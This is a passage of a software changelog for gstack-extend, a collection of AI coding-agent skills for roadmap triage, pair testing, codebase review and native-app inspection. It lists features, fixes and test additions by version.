- New `docs/shared-infra.txt` (per-project): hand-curated list of files where two parallel tracks overlapping is always a SHARED_INFRA collision. Supports `*` globs, `{a,b}` brace expansion, and `#` comments. Loaded once per audit run via `find -path`.
- 34 new test cases in `scripts/test-roadmap-audit.sh` covering size caps (happy path + every failure axis + env overrides + non-numeric), collisions (disjoint/PARALLEL/SHARED_INFRA/cross-Group-excluded/legacy-excluded), shared-infra glob (literal/`*`/brace/comments), style lint, touches parsing (whitespace/wrong order), max-tracks-per-Group, and a load-bearing regression assertion that the repo's own migrated `docs/ROADMAP.md` passes the full audit.

### Changed
- `skills/roadmap.md` Rule 1 reframed: "A Group is a wave of PRs that land together — parallel-safe within, sequential between. Create a new Group whenever dependency ordering demands it OR parallel tasks would collide on files." Kept the existing "Group" vocabulary (no rename) to preserve freshness-scan provenance lookups and existing user docs.
- `bin/roadmap-audit` `check_structure()` now detects `_touches:_` appearing before the italic metadata line and emits a clear error (previously misreported as "missing risk level").
- `docs/ROADMAP.md` migrated to the new two-line metadata format. Track 1B deleted (all tasks were shared-infra → moved to Group 1 Pre-flight); Track 1A flattened to its only non-shared-infra task.

### Why
Two recurring failure modes of `/roadmap`: tracks too big for a single PR (get split mid-implementation) and "parallel" tracks that actually conflict (shared-infra files not modeled). The skill now enforces size as a hard invariant and computes collisions from explicit `_touches:_` sets instead of relying on informal "primary files" vibes. See `~/.gstack/projects/kbitz-gstack-extend/ceo-plans/2026-04-18-roadmap-track-sizing.md` for the full decision trail (3 adversarial review rounds, score 8.0/10).

## [0.8.11] - 2026-04-16

### Fixed
- Freshness scan in `/roadmap` now only considers commits made AFTER a task was introduced. Previously, `--since="4 weeks ago"` credited old commits as potential fixes for recently-added TODOs, producing false positives. Now uses `git log -S` to find each task's introduction date, then filters with `--after`.
- Step 2a (Keep or Kill) now has an explicit, date-guarded file-activity check instead of relying on ad-hoc LLM behavior.
- Freshness scan display shows "since introduced (date)" instead of "in last N weeks" so you can see the temporal anchor.

## [0.8.10] - 2026-04-15

### Added
- GitHub Action (`auto-tag.yml`) to create git tags automatically when VERSION changes on merge to main. Idempotent: skips if tag already exists.
- Update-check and 4-digit version tests in `test-update.sh`: semver comparisons, regex validation, upgrade detection with MICRO versions.
- Versioning section in README defining MAJOR.MINOR.PATCH.MICRO semantics.

### Changed
- Version validation regex in `bin/update-check` tightened from `^[0-9]+\.[0-9.]+$` to `^[0-9]+\.[0-9]+\.[0-9]+(\.[0-9]+)?$`. Now rejects malformed versions (double dots, trailing dots, 5+ segments) while accepting X.Y.Z and X.Y.Z.W.

### Fixed
- Added gist bridge comment in `bin/update-check` documenting why the old gist URL (pre-0.8.8.1) must be kept alive as a permanent upgrade bridge.
- `bin/roadmap-audit`: replaced bash 4+ associative arrays (`declare -A`, `local -A`) with bash 3-compatible helpers. The old code crashed on stock macOS (bash 3.2), silently skipping `check_unprocessed()` and `check_mode()`. Fixed 3 pre-existing test failures.
- `scripts/test-update.sh`: updated setup test expectations from 2 to 3 default skills (full-review was added in v0.8.0 but test wasn't updated). Fixed 2 pre-existing test failures.

## [0.8.9.0] - 2026-04-14

### Changed
- Roadmap audit now accepts 4-digit versions (`X.Y.Z.W`). The MICRO segment enables finer-grained bumps for doc-only and config changes. Previously, any 4-digit version was flagged as invalid SemVer.

## [0.8.8.1] - 2026-04-14

### Added
- MIT LICENSE file for open source distribution.

### Changed
- Update check now uses `raw.githubusercontent.com` instead of private gist for version lookups.
- README clone URL switched from SSH to HTTPS for public accessibility.
- Anonymized internal project references in design docs and implementation guide.

### Removed
- Gist sync GitHub Action (`.github/workflows/sync-version.yml`) — no longer needed with raw GitHub URL.
- Archived design docs (`docs/archive/`) containing internal project references.

## [0.8.8] - 2026-04-13

### Changed
- /roadmap triage mode now runs the freshness scan (Step 3.5) before classifying items into groups. Previously, triage slotted new items into potentially-complete groups because the freshness scan was gated to `/roadmap update` only. Now stale/completed tasks are always cleaned before new items get placed.
- Triage mode no longer exits early when the Unprocessed section is empty if stale items need cleaning. The freshness scan runs first, then exits if nothing was found.
- Update mode pipeline order corrected: audit → freshness scan → triage (was audit → triage → freshness scan).

## [0.8.7] - 2026-04-12

### Added
- Lookahead display in /pair-review Phase 2: every test item now shows a preview of the next item inline (_Next up: N+1. description_), so the user can start testing it immediately while waiting for the agent to process. Reduces perceived wait time to near zero.
- Batch mode for /pair-review: "Batch: next 3" option presents 3 items at once with "All pass" / "Report results" responses. Cuts round-trips by 3x for rapid testing sessions. Natural language triggers: "batch", "faster", "speed up".
- Fast path optimization for PASS/SKIP: agent uses cached lookahead data and parallelizes state writes (group file + session.yaml in same turn), avoiding unnecessary re-reads between items.

## [0.8.6] - 2026-04-11

### Added
- Structural assessment step (Step 3-pre) for triage and update modes: before classifying new items into existing Groups/Tracks, the skill now steps back and assesses whether the structure still fits. Offers full reorganization when drift is detected.
- Post-freshness-scan structural assessment (Step 3.5f): after removing completed tasks, checks if remaining structure is lopsided or broken.
- Deterministic task extraction (`check_task_list()` in audit script): parses ROADMAP.md into structured TASK lines so reorg uses a reliable task inventory instead of LLM-based extraction.
- Structural fitness metrics (`check_structural_fitness()` in audit script): computes group/track sizes and imbalance ratio as concrete signals for the structural assessment.
- Future item re-triage during reorganization: when structural reorganization is approved, Future items are re-evaluated for current-phase promotion.
- Mode-aware skip instruction after reorg: triage skips to Step 4, update proceeds to freshness scan.
- Reorg-specific commit messages distinguishing structural reorganization from plain triage.
- 15 new audit tests (84 total) covering task list parsing and structural fitness computation.

### Fixed
- Keep/kill step (Step 2a) clarified as overhaul-mode-only. Resolves pre-existing contradiction where triage mode was described as running keep/kill in one place and skipping it in another.

## [0.8.5] - 2026-04-10

### Added
- `/roadmap update` subcommand: incremental refresh mode that processes new unprocessed items, scans ROADMAP.md tasks against git reality for completed and unblocked work, and updates PROGRESS.md. Never exits early when the Unprocessed section is empty.
- Freshness scan (Step 3.5): detects potentially completed tasks via recent git commits on referenced files, detects unblocked tasks when blocker conditions resolve, presents findings for user confirmation before modifying ROADMAP.md.
- Mode-specific commit messages for overhaul, triage, and update modes.
- 4 new tests for PROGRESS_LATEST version parsing (69 total).

### Fixed
- PROGRESS_LATEST parsing bug: was using `head -1` which returned the first table row regardless of order. Now uses semver comparison to find the highest version, independent of table ordering.
- Four-segment versions (invalid SemVer) in PROGRESS.md are now excluded from PROGRESS_LATEST output while still being flagged as lint findings.

## [0.8.4] - 2026-04-07

### Added
- Full doc discovery in `/roadmap`: scans all .md files for scattered TODOs (checkboxes, TODO:/FIXME:/HACK:/XXX: markers, section headings, effort markers), extracts actionable items, deduplicates against existing TODOS.md/ROADMAP.md, and merges confirmed items with `[discovered:<filepath>]` provenance tags.
- Doc reclassification offers: after extracting TODOs from a file like plan.md, offers to rewrite the remaining content as a properly-named spec in docs/designs/, delete just the TODO sections, or leave as-is with drift detection.
- Doc inventory audit check: lists all .md files with TODO-pattern counts and doc type classification.
- Scattered TODOs audit check: flags non-standard .md files containing TODO-like patterns.
- Shared `find_scannable_md_files()` helper with proper exclusion list (known docs, archive, .context, node_modules, vendor).
- `count_todo_patterns()` with fenced code block exclusion supporting both backtick and tilde fences, including nested fence handling.
- 17 new tests for doc discovery checks (65 total).

## [0.8.3] - 2026-04-06

### Added
- Opinionated doc location check in `/roadmap` audit: root docs (README, CHANGELOG, CLAUDE.md, VERSION, LICENSE) stay in root, everything else (TODOS, ROADMAP, PROGRESS, designs, archive) belongs in docs/. Flags misplaced files as advisory findings. Suggests creating docs/ when it doesn't exist.
- Archive candidate detection: flags design docs in `docs/designs/` that reference a shipped version (version <= current VERSION) as candidates for archiving to `docs/archive/`.
- `semver_lte()` function in shared semver library for version comparison.
- 12 new tests for doc location and archive candidate checks (48 total).

### Changed
- Documentation Taxonomy table now includes a Location column showing where each doc should live.
- Duplicate doc detection messages updated from "pick one location" to "should be in docs/ only" for consistency with new location opinions.

## [0.8.2] - 2026-04-06

### Changed
- `/roadmap` triage now presents each TODO one-by-one instead of clustering by area. Each item gets its own AskUserQuestion with full description and git provenance (when introduced, which PR). Removes smart batching logic that forced extra round-trips to drill into clusters.

## [0.8.1] - 2026-04-06

### Changed
- Fixed invalid four-segment version 0.4.1.1 → removed (folded into 0.4.1).

### Added
- Phase-aware triage step in `/roadmap` (new Step 2 between audit and restructuring). Keep/kill decisions with auto-suggest kills (stale file refs, missed DONE markers), smart batching by area, and phase assignment (current vs future) before Group/Track structuring.
- `## Future` section in ROADMAP.md for items deferred to a future phase. Not organized into Groups/Tracks, just a flat list with deferral reasons.
- Phase header on ROADMAP.md title (`# Roadmap — Phase N (vX.x)`).
- Contextual vocabulary lint: "Phase" reclaimed for top-level scoping (title, Future section) while remaining banned inside Group/Track sections. State machine in `check_vocab_lint()` with whitelist approach.
- Future-only roadmap support: `check_structure()` and `detect_mode()` recognize ROADMAP.md with only a `## Future` section as valid (triage mode, not overhaul).
- Triage mode phase integration: new inbox items get phase-assigned before Group/Track placement.
- 9 new tests (37 total): contextual Phase vocab lint (6), Future section structure (2), Future-only mode detection (1).

### Changed
- Tighter `## Future` heading match in audit script (`^## Future($| \()`) to avoid matching `## Futures` or `## Future Work`.
- Triage mode sub-steps renumbered (3a-3f) to reflect new Step 2 insertion.
- Rule 8 updated: Unprocessed items are now drained by triage (Step 2), not preserved during overhaul.

## [0.8.0] - 2026-04-06

### Added
- New `/full-review` skill: weekly codebase review pipeline with 3 specialized agents (reviewer, hygiene, consistency-auditor) dispatched in parallel. Root-cause clustering synthesizes findings into actionable clusters for human triage (approve/reject/defer). Approved findings written to TODOS.md as `[full-review]` source-tagged items. Dedup against ROADMAP.md prevents re-flagging tracked issues. Incremental state checkpointing for resume support. Designed to feed into `/roadmap` for execution topology.

## [0.7.0] - 2026-04-06

### Added
- New `/roadmap` skill for documentation restructuring. Reorganizes project docs into Groups > Tracks > Tasks with dependency-chain ordering and file-ownership grouping for parallel agent execution.
- Deterministic audit script (`bin/roadmap-audit`) with 8 checks: vocabulary lint, structure validation, staleness detection, version audit, taxonomy check, dependency integrity, unprocessed item detection, and mode detection.
- Two-mode behavior: overhaul (first run, full restructure) and triage (process only new items from the inbox).
- TODOS.md/ROADMAP.md split: TODOS.md is now a pure inbox where other skills dump unprocessed items. ROADMAP.md is the structured execution plan owned by `/roadmap`.
- `/pair-review` now writes bugs to TODOS.md's `## Unprocessed` section with `[pair-review]` source tags.
- Shared semver comparison library (`bin/lib/semver.sh`) extracted from `bin/update-check`.
- 28 new tests for the audit script (`scripts/test-roadmap-audit.sh`).

## [0.6.3] - 2026-04-06

### Changed
- `/browse-native` is now opt-in (beta). Default `./setup` only installs `/pair-review`. Use `./setup --with-native` to also install browse-native.
- README updated with skill maturity status table and separate beta install instructions.
- Setup script rejects unknown flags instead of silently falling through to default install.

## [0.6.2] - 2026-04-05

### Fixed
- `bin/update-run` no longer destroys non-main branch work. Replaced `git reset --hard origin/main` with `checkout main` + `pull --ff-only`. Safely switches back to the original branch after upgrade, restores stashed changes on the correct branch, and fails safely if main has diverged locally.
- Skill preamble update-check guard now fires regardless of where the repo is cloned. Replaced `$HOME/.claude/skills/` path prefix check with `[ -x "$_EXTEND_ROOT/bin/update-check" ]`.

### Added
- Smart next-step suggestion at pair-review completion. Checks `gstack-review-read` for existing review logs and diff size against main. If no review has been run and changes exceed 30 lines, nudges toward `/review` before `/ship`. Trivial changes or already-reviewed branches go straight to `/ship`.
- Test suite for update and install pipeline (`scripts/test-update.sh`): 17 tests covering update-run (happy path, non-main branch switch, dirty worktree restore, ff-only failure, missing args) and setup (default install, uninstall).

## [0.6.1] - 2026-04-05

### Fixed
- Standardized /pair-review question presentation: all user-facing prompts now use AskUserQuestion with explicit options instead of free-form text. Eliminates inconsistent question styles across workspaces (yes/no vs pass/fail/skip vs multiple choice).
- Added Conductor visibility awareness: new "action receipt" pattern ensures important status updates (bug parked, fix committed, build succeeded) are included in the visible prompt, not hidden in collapsed intermediate messages.

### Added
- New "Conductor Visibility Rule" section in pair-review skill defining the AskUserQuestion-first and action receipt conventions.

## [0.6.0] - 2026-04-05

### Added
- Auto-update system for all skills. Skills check for new versions on each invocation via `bin/update-check` (private gist VERSION comparison, pure bash semver, 60min/720min cache TTL, escalating snooze backoff). Inline upgrade flow in each skill preamble: auto-upgrade if configured, otherwise AskUserQuestion with 4 options (upgrade now, always auto-upgrade, snooze, disable checks). `bin/update-run` handles the upgrade (git stash + fetch + reset --hard + setup). `bin/config` provides simple key=value config management. GitHub Action syncs VERSION to gist on push to main. Global-install only (per-project installs skip update checks). State stored in `~/.gstack-extend/`.

## [0.5.0] - 2026-04-05

### Added
- Bug parking for /pair-review: note unrelated bugs during testing without interrupting the flow. Bugs are parked to `parked-bugs.md`, triaged at group completion (fix now, defer to TODOS.md, or keep parked), and remaining bugs are processed in a post-testing fix queue (Phase 2.5). Designed to avoid `git add -u` sweeping TODOS.md changes into fix commits by deferring classification to group boundaries.

### Fixed
- Corrected TODOS.md path reference in Phase 1 test plan generation (was `TODOS.md`, now `docs/TODOS.md`).

## [0.4.1] - 2026-04-04

### Added
- Setup script (`setup`) for installing skill symlinks into `~/.claude/skills/`. Handles install and `--uninstall` with ownership verification (only removes symlinks it created).

### Changed
- Updated README installation instructions: two clear paths (global install and per-project install), both using the new setup script. Previously claimed skills were auto-discovered after cloning, which was incorrect.
- Renamed project from gstack-native to gstack-extend across all in-repo references: README, CLAUDE.md, setup script, design docs, and TODOS.

### Fixed
- Renamed pair-review skill's context directory from `.context/test-session/` to `.context/pair-review/` to match the skill name.

## [0.4.0] - 2026-04-04

### Added
- New /pair-review skill (skills/pair-review.md): pair testing session manager that guides humans through manual testing with persistent state. Generates grouped test plans from diffs, manages the test-fix-retest loop with group-level checkpoints, discovers deploy recipes, and supports cross-machine resume. Works for any project type (web, native, CLI).
- Design doc: docs/designs/pair-review.md (approved via /office-hours, reviewed via /plan-ceo-review and /plan-eng-review).
- Skill routing for /pair-review in CLAUDE.md.
- New TODOs: PR comment integration (P1), validation script (P1), multi-agent orchestration (P2), repo rename (P2).

## [0.3.1] - 2026-04-04

### Added
- Implementation guide for adding debug infrastructure to new SwiftUI apps (docs/debug-infrastructure-guide.md). Documents all six components from the reference implementation with code examples, wiring instructions, and a verification checklist.
- Skill now detects missing infrastructure at setup and guides users to add it before falling back to degraded mode. Explains what's lost without instrumentation and offers to help implement it (~400 lines Swift, ~15 min with CC).

### Changed
- Moved skill to `skills/browse-native.md` (preparing for multi-skill layout).
- Moved design docs to `docs/archive/` (historical decision records, not active references).
- Promoted implementation guide to `docs/` root (living reference used by the skill).

## [0.3.0] - 2026-04-04

### Changed
- Replaced Peekaboo CLI with inside-out debug infrastructure. The app now instruments itself (screenshots, layout probes, state dumps) and the agent communicates via filesystem triggers and osascript.
- Rewrote /browse-native skill around the new interaction pattern: trigger snapshot, read structured data + screenshots, act via osascript/keyboard, verify.
- Rewrote validation gates: Gate 1 validates snapshot bundles, Gate 2 tests osascript interaction, Gate 3 measures see-act-see cycle latency (<3000ms).
- Three instrumentation tiers: full (probes + state + screenshots), partial (state + screenshots), and degraded (osascript + screencapture only).
- Updated TODOS.md: obsoleted 5 Peekaboo-era items, added new P1/P2 backlog.
- Updated roadmap: Phase 2 is now UI Truth Layer, Phase 3 is /qa-native redesign.

### Added
- Design doc: docs/archive/inside-out-debugging.md (approved, covers snapshot bundle spec, trigger protocol, osascript primitives, architectural decisions).
- Color and alignment rules: skill instructs the agent to always use probe data for precise comparisons, never rely on screenshot vision alone.
- Degraded mode: skill works with uninstrumented apps via osascript + screencapture.
- Skill routing rules in CLAUDE.md.

### Removed
- Peekaboo CLI dependency. No external tools required.
- scripts/detect-host-app.sh (Peekaboo permission detection).

## [0.2.0] - 2026-03-27

### Changed
- Skill rewrite from hands-on feedback: focused interaction tool, mandatory target, capability probe, keyboard-first mode for sparse AX trees.

## [0.1.0] - 2026-03-24

### Added
- Initial /browse-native skill with Peekaboo CLI, validation gates, design doc.
